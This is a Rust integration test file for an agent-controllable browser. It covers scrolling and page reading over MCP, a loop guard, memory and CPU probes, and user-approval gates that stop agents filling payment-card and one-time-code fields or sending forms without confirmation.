    eprintln!("it371 quiet: {quiet:#?}");
    assert!(
        quiet[..3]
            .iter()
            .all(|s| s.contains("new items came") || s.contains("the page grew")),
        "{quiet:?}"
    );
    assert!(quiet[3].contains("at the end of the page"), "{quiet:?}");

    // `to_end`: one call scrolls until no more comes, and `then` reads what came.
    let opened = tool("open_page", json!({"url": fx.url("/feed-quiet?again=1")}));
    eprintln!(
        "it371 reopened: {}",
        opened.lines().next().unwrap_or_default()
    );
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let end = tool(
        "scroll",
        json!({"page": page, "to_end": true, "then": "read Post 40"}),
    );
    eprintln!("it371 to_end: {end}");
    assert!(end.starts_with("scrolled to the end:"), "{end}");
    assert!(end.contains("20 new items came"), "{end}");
    assert!(end.contains("Post 40"), "{end}");

    // Posts that are plain `div`s, no list items: still counted (the same kind, side by side, many of them). They
    // read "0 new items came" on such a site, though all of them had loaded.
    let opened = tool("open_page", json!({"url": fx.url("/feed-divs")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let end = tool("scroll", json!({"page": page, "to_end": true}));
    eprintln!("it371 to_end on divs: {end}");
    assert!(end.contains("20 new items came"), "{end}");

    // read_pages: more than 8 pages in one call, and `find` gives only the parts with the words.
    let urls: Vec<String> = (0..9).map(|i| fx.url(&format!("/feed?n={i}"))).collect();
    let all = tool("read_pages", json!({"urls": urls, "find": "Post 3"}));
    assert_eq!(all.matches("## ").count(), 9, "{all}");
    assert!(all.contains("Post 3") && !all.contains("Post 17"), "{all}");
    let whole = tool("read_pages", json!({"urls": &urls[..1]}));
    assert!(whole.contains("Post 17"), "{whole}");
    assert!(
        all.len() < whole.len() * 9 / 2,
        "find keeps it small: {} vs {}",
        all.len(),
        whole.len()
    );
    app.quit();
}

/// A profile whose settings turn the loop guard on.
fn loop_guard_profile() -> tempfile::TempDir {
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(
        profile.path().join("settings.json"),
        r#"{"loop_guard": true}"#,
    )
    .unwrap();
    profile
}

/// IT-373: agents don't type into payment card or one-time code fields unless the user's setting allows it
/// (`card-and-code-fields`, refused by default): `forbidden`, pointing to `ask_user_to_fill`. An ordinary field beside
/// them, and a password field on a sign-in form, are typed into as before. `pw approval` lets them in.
#[test]
#[ignore]
fn it373_card_and_code_fields() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let profile = app.profile().to_path_buf();
    let mut a = Agent::connect(&profile);
    a.ok("hello", json!({"protocol": "0.1", "token": "shopper"}));
    let p = a.ok("page.open", json!({"url": fx.url("/checkout")}))["page"].clone();
    let fill = |a: &mut Agent, sel: &str| {
        a.call(
            "act.fill",
            json!({"page": p, "target": {"selector": sel}, "value": "4111111111111111"}),
        )
    };
    assert!(fill(&mut a, "#name").is_ok(), "an ordinary field");
    assert!(fill(&mut a, "#note").is_ok(), "an ordinary field");
    for sel in ["#num", "#exp", "#csc", "#otp"] {
        assert_eq!(fill(&mut a, sel), Err("forbidden".into()), "{sel}");
        let msg = a.last_error["message"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert!(
            msg.contains("card-and-code-fields") && msg.contains("ask_user_to_fill"),
            "{sel}: {msg}"
        );
    }
    let typed = a.call(
        "act.type",
        json!({"page": p, "target": {"selector": "#csc"}, "text": "123"}),
    );
    assert_eq!(typed, Err("forbidden".into()), "typing as well as filling");

    // A password on a sign-in form is still the agent's task.
    let login = a.ok("page.open", json!({"url": fx.url("/login")}))["page"].clone();
    let pw = a.call(
        "act.fill",
        json!({"page": login, "target": {"selector": "input[type=password]"}, "value": "secret"}),
    );
    assert!(pw.is_ok(), "a password field: {pw:?}");

    // The user lets them in.
    let bundle = pw_stress::app::bundle_path().expect("PUROWSER_APP");
    let out = std::process::Command::new(bundle.join("Contents/MacOS/pw"))
        .arg("--profile")
        .arg(&profile)
        .args(["approval", "card-and-code-fields", "allow"])
        .output()
        .expect("pw runs");
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(fill(&mut a, "#num").is_ok(), "allowed by the user");
    // What was typed there is never read back; an ordinary field's value is.
    let tree = a.ok("tree.view", json!({"page": p}));
    fn find<'a>(nodes: &'a Value, name: &str) -> Option<&'a Value> {
        nodes.as_array()?.iter().find_map(|n| {
            if n["name"] == name {
                Some(n)
            } else {
                find(&n["kids"], name)
            }
        })
    }
    let card = find(&tree["nodes"], "Card number").expect("the card number field");
    assert!(card.get("value").is_none_or(|v| v == ""), "{card}");
    let note = find(&tree["nodes"], "Delivery note").expect("the note field");
    assert_eq!(note["value"], "4111111111111111", "{note}");
    app.quit();
}

/// IT-372: the loop guard. A page whose observer never lets go (`/spin`) keeps answering and its web
/// process stays small with the guard on, and what looped is kept in the profile's logs; a scheduler that queues
/// its jobs through an observer keeps their order; the setting is off by default and Settings turns it on.
#[test]
#[ignore]
fn it372_loop_guard() {
    let fx = Fixtures::start();
    let title = |app: &mut App| {
        app.active_tab()["title"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    {
        let before = web_pids();
        let mut app = App::launch_in(loop_guard_profile(), &["--control", &fx.url("/spin")]);
        app.wait(None, "finished", 0);
        let pids: Vec<u32> = web_pids()
            .into_iter()
            .filter(|p| !before.contains(p))
            .collect();
        // The loop starts two seconds after the load; ten seconds of it would add some 350 MB without the guard.
        std::thread::sleep(Duration::from_secs(12));
        assert_eq!(app.eval("document.title"), "Spin", "the page answers");
        let mb = |pid: u32| -> u64 {
            footprint_of(pid)
                .split_whitespace()
                .next()
                .and_then(|n| n.parse().ok())
                .unwrap_or(0)
        };
        let most = pids.iter().map(|p| mb(*p)).max().unwrap_or(0);
        assert!(most < 300, "the web process stays small: {most} MB");
        let loops = app.profile().join("logs").join("loops");
        let report = std::fs::read_dir(&loops)
            .expect("a report was kept")
            .filter_map(Result::ok)
            .map(|e| std::fs::read_to_string(e.path()).unwrap())
            .next()
            .expect("a report was kept");
        let report: Value = serde_json::from_str(&report).unwrap();
        assert!(
            report["url"].as_str().unwrap().ends_with("/spin"),
            "{report}"
        );
        assert!(
            report["callback"]
                .as_str()
                .unwrap()
                .contains("paddingBottom"),
            "the callback's source: {report}"
        );
        assert!(
            report["made"].as_str().unwrap().contains("/spin"),
            "where the observer was made: {report}"
        );
        assert_eq!(report["records"][0]["attribute"], "style", "{report}");
        assert_eq!(
            std::fs::read_dir(&loops).unwrap().count(),
            1,
            "said once for the page"
        );
        app.quit();
    }
    // Jobs queued through an observer on a text node keep their order against a timer: 100,000 of them in one go.
    {
        let url = fx.url("/sched?jobs=100000&work=0");
        let mut app = App::launch_in(loop_guard_profile(), &["--control", &url]);
        app.wait(None, "finished", 0);
        app.until("the chain ends", |s| {
            s["windows"][0]["tabs"][0]["title"] != "running"
        });
        assert_eq!(title(&mut app), "chain,timer");
        app.quit();
    }
    // Off by default; the checkbox turns it on and it is remembered.
    let mut app = App::launch(&["--control", &fx.url("/")]);
    app.wait(None, "finished", 0);
    let settings = |app: &mut App, action: &str| {
        app.call(Command::SettingsWindow {
            action: action.into(),
        })
    };
    settings(&mut app, "open");
    assert_eq!(settings(&mut app, "state")["loop_guard"], false);
    settings(&mut app, "pick:loop_guard:on");
    assert_eq!(settings(&mut app, "state")["loop_guard"], true);
    let profile = app.quit_keep_profile();
    let saved = std::fs::read_to_string(profile.path().join("settings.json")).unwrap();
    let saved: Value = serde_json::from_str(&saved).unwrap();
    assert_eq!(saved["loop_guard"], true);
}

/// Probe: does the loop guard change what pages do? A scheduler that queues jobs through an observer,
/// with and without it (the title says the order; `chain,timer` is right); then real sites with it on: whether it
/// stepped in (a report in the profile's logs). `PROBE_SITES="https://a https://b" cargo xtask it -- probe_yield
/// --nocapture`. Prints; asserts nothing.
#[test]
#[ignore]
fn probe_yield() {
    let fx = Fixtures::start();
    let title = |app: &mut App| {
        app.active_tab()["title"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let launch = |on: bool, url: &str| {
        if on {
            App::launch_in(loop_guard_profile(), &["--control", url])
        } else {
            App::launch(&["--control", url])
        }
    };
    if std::env::var("PROBE_SITES_ONLY").is_err() {
        for (jobs, work) in [(5000, "0"), (100000, "0"), (5000, "0.2")] {
            for on in [false, true] {
                let mut app = launch(on, &fx.url(&format!("/sched?jobs={jobs}&work={work}")));
                app.wait(None, "finished", 0);
                let started = Instant::now();
                let mut t = title(&mut app);
                while t == "running" && started.elapsed() < Duration::from_secs(20) {
                    std::thread::sleep(Duration::from_millis(200));
                    t = title(&mut app);
                }
                eprintln!("probe: sched jobs={jobs} work={work}ms guard={on}: {t}");
                app.quit();
            }
        }
    }
    let sites = std::env::var("PROBE_SITES").unwrap_or_default();
    for site in sites.split_whitespace() {
        let mut app = launch(true, site);
        app.wait(None, "finished", 0);
        std::thread::sleep(Duration::from_secs(6));
        for _ in 0..6 {
            let _ = app.try_call(Command::Eval {
                tab: None,
                js: "scrollBy(0, innerHeight * 2); ''".into(),
            });
            std::thread::sleep(Duration::from_millis(700));
        }
        let reports =
            std::fs::read_dir(app.profile().join("logs").join("loops")).map_or(0, |d| d.count());
        eprintln!(
            "probe: site {site}: {reports} report(s), title={:?}",
            title(&mut app)
        );
        app.quit();
    }
}

fn web_pids() -> Vec<u32> {
    let out = std::process::Command::new("pgrep")
        .arg("-f")
        .arg("com.apple.WebKit.WebContent")
        .output()
        .unwrap();
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .filter_map(|l| l.trim().parse().ok())
        .collect()
}

fn footprint_of(pid: u32) -> String {
    let out = std::process::Command::new("footprint")
        .arg(pid.to_string())
        .output()
        .unwrap();
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .find(|l| l.contains("Footprint:"))
        .and_then(|l| l.split("Footprint:").nth(1))
        .map(|l| l.split('(').next().unwrap_or("?").trim().to_string())
        .unwrap_or_else(|| "?".into())
}

/// Probe: a page whose observer never lets go (`/spin`); its web process's footprint each two seconds.
/// `PUROWSER_SCROLLERS=Always|WhenScrolling PROBE_SECS=30 cargo xtask it -- probe_spin_memory --nocapture`.
/// Prints; asserts nothing.
#[test]
#[ignore]
fn probe_spin_memory() {
    let secs: u64 = std::env::var("PROBE_SECS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(30);
    let style = std::env::var("PUROWSER_SCROLLERS").unwrap_or_default();
    let web = || -> Vec<u32> {
        let out = std::process::Command::new("pgrep")
            .arg("-f")
            .arg("com.apple.WebKit.WebContent")
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect()
    };
    let footprint = |pid: u32| -> String {
        let out = std::process::Command::new("footprint")
            .arg(pid.to_string())
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .find(|l| l.contains("Footprint:"))
            .and_then(|l| l.split("Footprint:").nth(1))
            .map(|l| l.split('(').next().unwrap_or("?").trim().to_string())
            .unwrap_or_else(|| "?".into())
    };
    let fx = Fixtures::start();
    let before = web();
    let env: Vec<(&str, &str)> = if style.is_empty() {
        vec![]
    } else {
        vec![("PUROWSER_SCROLLERS", style.as_str())]
    };
    let path = std::env::var("PROBE_PAGE").unwrap_or_else(|_| "/spin".into());
    let mut app = App::launch_env(&["--control", &fx.url(&path)], &env);
    app.wait(None, "finished", 0);
    let pids: Vec<u32> = web().into_iter().filter(|p| !before.contains(p)).collect();
    eprintln!("probe: scroll bars {style:?}, web processes {pids:?}");
    let started = Instant::now();
    while started.elapsed() < Duration::from_secs(secs) {
        let f: Vec<String> = pids.iter().map(|p| footprint(*p)).collect();
        eprintln!(
            "probe: {:>3}s  {}",
            started.elapsed().as_secs(),
            f.join(", ")
        );
        std::thread::sleep(Duration::from_secs(2));
    }
    if std::env::var("PROBE_HEAP").is_ok() {
        for p in &pids {
            let out = std::process::Command::new("heap")
                .arg("-s")
                .arg(p.to_string())
                .output()
                .unwrap();
            let text = String::from_utf8_lossy(&out.stdout).to_string();
            for l in text
                .lines()
                .skip_while(|l| !l.contains("CLASS_NAME"))
                .take(8)
            {
                eprintln!("probe: heap {p}: {l}");
            }
        }
    }
    app.quit();
}

/// Probe: does the page helper make a busy page's memory grow? The same never-resting chat page as the user's
/// tab (no helper) and as an agent's tab looked at and read in a loop; each web process's footprint over time.
/// Prints; asserts nothing. `PROBE_SECS=60 cargo xtask it -- probe_helper_memory --nocapture`.
#[test]
#[ignore]
fn probe_helper_memory() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let secs: u64 = std::env::var("PROBE_SECS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(60);
    let web = || -> Vec<u32> {
        let out = std::process::Command::new("pgrep")
            .arg("-f")
            .arg("com.apple.WebKit.WebContent")
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect()
    };
    let footprint = |pid: u32| -> String {
        let out = std::process::Command::new("vmmap")
            .arg("--summary")
            .arg(pid.to_string())
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .find(|l| l.starts_with("Physical footprint:"))
            .map(|l| l.split_whitespace().last().unwrap_or("?").to_string())
            .unwrap_or_else(|| "?".into())
    };
    let fx = Fixtures::start();
    let before = web();
    let mut app = App::launch(&["--control", &fx.url("/churn")]);
    app.wait(None, "finished", 0);
    std::thread::sleep(Duration::from_secs(2));
    let user: Vec<u32> = web().into_iter().filter(|p| !before.contains(p)).collect();
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "probe");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let opened = tool("open_page", json!({"url": fx.url("/churn")}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    std::thread::sleep(Duration::from_secs(1));
    let agent: Vec<u32> = web()
        .into_iter()
        .filter(|p| !before.contains(p) && !user.contains(p))
        .collect();
    eprintln!("probe: user tab processes {user:?}, agent tab processes {agent:?}");
    let mode = std::env::var("PROBE_MODE").unwrap_or_else(|_| "calls".into());
    let started = Instant::now();
    let mut calls = 0;
    let mut next = 0;
    while started.elapsed() < Duration::from_secs(secs) {
        if mode == "calls" {
            tool("view", json!({"page": page}));
            tool("read", json!({"page": page, "format": "text"}));
            calls += 2;
        } else {
            std::thread::sleep(Duration::from_millis(200));
        }
        if started.elapsed().as_secs() >= next {
            let f = |pids: &Vec<u32>| {
                pids.iter()
                    .map(|p| footprint(*p))
                    .collect::<Vec<_>>()
                    .join(",")
            };
            eprintln!(
                "probe: {:>3}s  user {}  agent {}  ({calls} calls)",
                started.elapsed().as_secs(),
                f(&user),
                f(&agent)
            );
            next += 10;
        }
    }
    app.quit();
}

/// IT-265: fewer round trips through MCP: `open_page` answers with the page, gives back a tab already
/// open at that URL (also one sent there, before its redirect), `read_pages` reads pages in parallel in one call,
/// and `site_files` finds a site's llms.txt and sitemaps.
#[test]
#[ignore]
fn it265_fewer_round_trips() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it265");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(v["id"], id);
        assert_eq!(v["result"]["isError"], false, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .to_string()
    };
    let first = tool("open_page", json!({"url": fx.url("/page?title=Alpha")}));
    assert!(first.starts_with("page "), "{first}");
    assert!(
        first.contains("[1]") || first.contains("Alpha"),
        "the page's elements come along: {first}"
    );
    let again = tool(
        "open_page",
        json!({"url": fx.url("/page?title=Alpha"), "then": "none"}),
    );
    assert!(again.starts_with("already open: page "), "{again}");
    assert_eq!(
        again.split_whitespace().nth(3),
        first.split_whitespace().nth(1),
        "the same tab"
    );
    let read = tool(
        "open_page",
        json!({"url": fx.url("/page?title=Beta"), "then": "read"}),
    );
    assert!(read.contains("Beta"), "{read}");
    let both = tool(
        "read_pages",
        json!({"urls": [fx.url("/page?title=One"), fx.url("/page?title=Two")]}),
    );
    assert!(both.contains("One") && both.contains("Two"), "{both}");
    let files = tool("site_files", json!({"url": fx.url("/page")}));
    assert!(
        files.contains("/llms.txt") && files.contains("Fixture docs"),
        "{files}"
    );
    assert!(files.contains("2 URLs"), "the sitemap's pages: {files}");
    assert!(
        files.contains("Sitemap: /sitemap.xml"),
        "robots.txt names it: {files}"
    );
    // read_pages closed its tabs; the two opened by hand remain.
    let pages = tool("list_pages", json!({}));
    assert_eq!(
        pages.lines().filter(|l| l.starts_with("page ")).count(),
        2,
        "{pages}"
    );

    // The confirm gate: Enter in a box whose form sends, and the Send button, first show what goes out.
    let chat = tool("open_page", json!({"url": fx.url("/chat")}));
    let chat_page = chat.split_whitespace().nth(1).unwrap().to_string();
    let ref_of = |text: &str, what: &str| -> u32 {
        text.lines()
            .find(|l| l.contains(what))
            .and_then(|l| l[1..].split(']').next())
            .and_then(|r| r.parse().ok())
            .unwrap_or_else(|| panic!("no {what} in {text}"))
    };
    let box_ref = ref_of(&chat, "textbox \"Message\"");
    let typed = tool(
        "type",
        json!({"page": chat_page, "ref": box_ref, "text": "hello", "submit": true}),
    );
    assert!(typed.contains("Enter not pressed: not done yet"), "{typed}");
    assert!(
        typed.contains("value=\"hello\""),
        "what goes out is shown: {typed}"
    );
    let send = ref_of(&tool("view", json!({"page": chat_page})), "button \"Send\"");
    let first = tool("click", json!({"page": chat_page, "ref": send}));
    assert!(first.starts_with("not done yet: this click"), "{first}");
    let done = tool(
        "click",
        json!({"page": chat_page, "ref": send, "confirm": true}),
    );
    assert!(done.starts_with("clicked"), "{done}");
    assert!(tool("read", json!({"page": chat_page})).contains("sent hello"));
    app.quit();
}

/// IT-266: an idle browser with agent control on stays idle. The journal writer used to wait zero seconds once
/// a flush was due with nothing to flush, spinning a core for as long as the browser ran.
#[test]
#[ignore]
fn it266_idle_with_control_stays_idle() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Idle")]);
    app.wait(None, "finished", 0);
    let cpu = |pid: u32| -> f64 {
        // `ps -o cputime`: [[dd-]hh:]mm:ss.cc of CPU used so far.
        let out = std::process::Command::new("ps")
            .args(["-o", "cputime=", "-p", &pid.to_string()])
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&out.stdout).trim().to_string();
        text.split(':').fold(0.0, |acc, part| {
            acc * 60.0 + part.parse::<f64>().unwrap_or(0.0)
        })
    };
    std::thread::sleep(Duration::from_secs(2));
    let before = cpu(app.pid());
    std::thread::sleep(Duration::from_secs(3));
    let used = cpu(app.pid()) - before;
    assert!(used < 0.5, "{used:.2} s of CPU in 3 s of idling");
    app.quit();
}

/// IT-267: a screenshot taken before the page has painted waits for its first paint instead of returning a blank
/// frame (2026-11-08: pages opened and shot at once came back white); a page that really is blank still comes
/// back promptly.
#[test]
#[ignore]
fn it267_screenshot_waits_for_first_paint() {
    use serde_json::json;
    let fx = Fixtures::start();
    // Pages are handed over as soon as they load, so the late page is shot before it paints.
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_READY_MAX_MS", "1")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "paint"}));
    let mut shoot = |path: &str| {
        let p = a.ok("page.open", json!({"url": fx.url(path)}))["page"].clone();
        let start = Instant::now();
        let shot = a.ok("page.screenshot", json!({"page": p, "format": "png"}));
        (shot["data"].as_str().unwrap().len(), start.elapsed())
    };

    let (blank, blank_took) = shoot("/paint/blank");
    assert!(
        blank_took < Duration::from_secs(2),
        "a blank page took {blank_took:?}"
    );
    // A white frame compresses to a small PNG; the painted page (a coloured block and text) is far larger.
    let (late, late_took) = shoot("/paint/late");
    assert!(
        late > blank + 10_000,
        "late page {late} base64 bytes vs blank {blank}: shot before it painted ({late_took:?})"
    );
    app.quit();
}

/// IT-268: in a browser automation started without dialogs and no one answering its bar, a question for the
/// user (network contents, HTTPS decryption, a copy of their tab, a secret value) fails at once with why,
/// instead of waiting out the approval timeout.
#[test]
#[ignore]
fn it268_unanswerable_question_fails_fast() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_TEST_ANSWERS", "0")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "nobody"}));
    let p = a.ok("page.open", json!({"url": fx.url("/secret")}))["page"].clone();
    for (method, params) in [
        (
            "net.config",
            json!({"contents": true, "timeout_ms": 30_000}),
        ),
        ("net.config", json!({"decrypt": true, "timeout_ms": 30_000})),
        ("page.fork_request", json!({"timeout_ms": 30_000})),
        (
            "act.fill_secret",
            json!({"page": p, "target": {"selector": "#pw"}, "timeout_ms": 30_000}),
        ),
    ] {
        let start = Instant::now();
        let kind = a
            .call(method, params.clone())
            .expect_err("no one can say yes");
        let took = start.elapsed();
        assert!(
            took < Duration::from_secs(2),
            "{method} {params} waited {took:?}"
        );
        let message = a.last_error["message"].as_str().unwrap_or_default();
        assert!(
            kind == "forbidden" && message.contains("PUROWSER_NO_DIALOGS"),
            "{method}: {kind} {message}"
        );
    }
    let net = a.ok("net.config", json!({}));
    assert_eq!(net["decrypt"], false);
    assert!(
        app.state()["windows"][0]["agent_bar"].is_null(),
        "nothing asked"
    );
    app.quit();
}

/// IT-106: `window.close()` from a popup closes its tab; the opener is unaffected.
#[test]
#[ignore]
fn it106_window_close() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "First");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/links"),
    });
    app.wait(None, "finished", s);
    let opener = tab_id(&app.active_tab());
    app.call(Command::ClickPage {
        selector: "#open".into(),
        modifiers: None,
    });
    app.until("popup", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "Opened" && t["active"] == true)
    });
    app.call(Command::ClickPage {
        selector: "#close".into(),
        modifiers: None,
    });
    let s = app.until("popup closed", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 1
    });
    assert_eq!(tab_id(&s["windows"][0]["tabs"][0]), opener);
    app.quit();
}

/// IT-110: a crash in the active tab reloads automatically once; a second crash within 30 s keeps the crashed
/// state, and a manual reload brings the page back.
#[test]
#[ignore]
fn it110_crash_recovery() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Victim");
    let s = app.seq();
    app.call(Command::KillWebProcess { tab: None });
    app.wait(None, "crashed", s);
    let s2 = app.wait(None, "finished", s);
    assert_eq!(
        app.active_tab()["overlay"],
        "none",
        "automatic reload after the first crash"
    );
    app.call(Command::KillWebProcess { tab: None });
    app.wait(None, "crashed", s2);
    std::thread::sleep(Duration::from_millis(700));
    assert_eq!(
        app.active_tab()["overlay"],
        "crashed",
        "crash loop: no second automatic reload"
    );
    let s = app.seq();
    app.call(Command::Reload);
    app.wait(None, "finished", s);
    let t = app.active_tab();
    assert_eq!(t["overlay"], "none");
    assert_eq!(t["title"], "Victim");
    app.quit();
}

/// IT-111: connection refused and DNS failures show the error state; cancellation is never an error.
#[test]
#[ignore]
fn it111_load_errors() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Before");
    // A port that was just free: connection refused (restricted ports like 9 are cancelled by WebKit instead).
    let closed = std::net::TcpListener::bind("127.0.0.1:0")
        .unwrap()
        .local_addr()
        .unwrap()
        .port();
    let s = app.seq();
    app.call(Command::Navigate {
        text: format!("http://127.0.0.1:{closed}/"),
    });
    app.wait(None, "failed", s);
    assert_eq!(app.active_tab()["overlay"], "error");

    let s = app.seq();
    app.call(Command::Navigate {
        text: "http://purowser-test.invalid/".into(),
    });
    app.wait(None, "failed", s);
    assert_eq!(app.active_tab()["overlay"], "error");

    // A navigation interrupted by another one (-999) is not an error.
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/slow?ms=1500"),
    });
    app.call(Command::Navigate {
        text: fx.url("/page?title=After"),
    });
    app.wait(None, "finished", s);
    let t = app.until("after", |s| s["windows"][0]["tabs"][0]["title"] == "After");
    assert_eq!(t["windows"][0]["tabs"][0]["overlay"], "none");
    let failed_after = t["windows"][0]["tabs"][0]["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e[0].as_u64().unwrap() > s && e[1] == "failed")
        .count();
    assert_eq!(failed_after, 0, "cancelled navigation reported as failure");
    app.quit();
}

/// IT-116: the UA carries a Safari-compatible token (header and navigator).
/// IT-117: plain http loads (ATS allows web content).
#[test]
#[ignore]
fn it116_it117_user_agent_and_plain_http() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/ua")]);
    app.wait(None, "finished", 0);
    let header = app.eval("document.getElementById('ua').textContent");
    let nav = app.eval("navigator.userAgent");
    for ua in [&header, &nav] {
        assert!(
            ua.contains("Version/") && ua.contains("Safari/"),
            "UA: {ua}"
        );
    }
    assert!(fx.url("/ua").starts_with("http://"));
    app.quit();
}

/// IT-119: a second instance on the same profile is rejected; the first keeps working.
#[test]
#[ignore]
fn it119_profile_lock() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Owner");
    let bundle = pw_stress::app::bundle_path().unwrap();
    let out = std::process::Command::new(pw_stress::app::binary(&bundle))
        .arg("--profile")
        .arg(app.profile())
        .env("PUROWSER_NO_DIALOGS", "1")
        .output()
        .expect("second instance");
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("profile in use"));
    assert_eq!(app.call(Command::Ping), "pong");
    app.quit();
}

/// IT-121: agent ownership is inherited by popups; forking copies history without touching the original.
#[test]
#[ignore]
fn it121_ownership_and_fork() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Human");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Human2"),
    });
    app.wait(None, "finished", s);
    let human = tab_id(&app.active_tab());

    let fork = app.call(Command::ForkTab {
        tab: human,
        owner: Some("agent:test".into()),
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(fork), "finished", 0);
    let tabs = app.tabs();
    let f = tabs.iter().find(|t| tab_id(t) == fork).unwrap();
    let h = tabs.iter().find(|t| tab_id(t) == human).unwrap();
    assert_eq!(f["owner"], "agent:test");
    assert_eq!(f["url"], fx.url("/page?title=Human2"));
    assert_eq!(f["can_go_back"], true, "fork keeps history");
    assert_eq!(h["owner"], "human");
    assert_eq!(
        h["active"], true,
        "fork opens in the background; the human tab stays selected"
    );
    assert_eq!(h["url"], fx.url("/page?title=Human2"), "original untouched");

    // A popup opened by the agent tab is an agent tab. (The user takes the tab over to drive it: watch mode,.)
    app.call(Command::SelectTab { tab: fork });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/links"),
    });
    app.wait(None, "finished", s);
    app.call(Command::ClickPage {
        selector: "#blank".into(),
        modifiers: None,
    });
    let st = app.until("agent popup", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 3
    });
    let popup = st["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["active"] == true)
        .unwrap()
        .clone();
    assert_eq!(popup["owner"], "agent:test");
    app.quit();
}

fn title_is(app: &mut App, want: &str) -> Value {
    let want = want.to_string();
    app.until(&format!("title {want}"), move |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["active"] == true && t["title"] == want.as_str())
    })
}

fn policy(
    accept: bool,
    prompt: Option<&str>,
    files: Vec<String>,
    downloads: Option<String>,
) -> Command {
    Command::SetPolicy {
        accept_dialogs: Some(accept),
        prompt_text: prompt.map(Into::into),
        files: Some(files),
        open_external: Some(false),
        downloads_dir: downloads,
    }
}

/// IT-107: alert / confirm / prompt are answered by the test policy.
#[test]
#[ignore]
fn it107_js_dialogs() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[&fx.url("/dialogs")]);
    app.wait(None, "finished", 0);
    app.call(policy(true, Some("typed"), vec![], None));
    app.call(Command::ClickPage {
        selector: "#alert".into(),
        modifiers: None,
    });
    title_is(&mut app, "alert-done");
    app.call(Command::ClickPage {
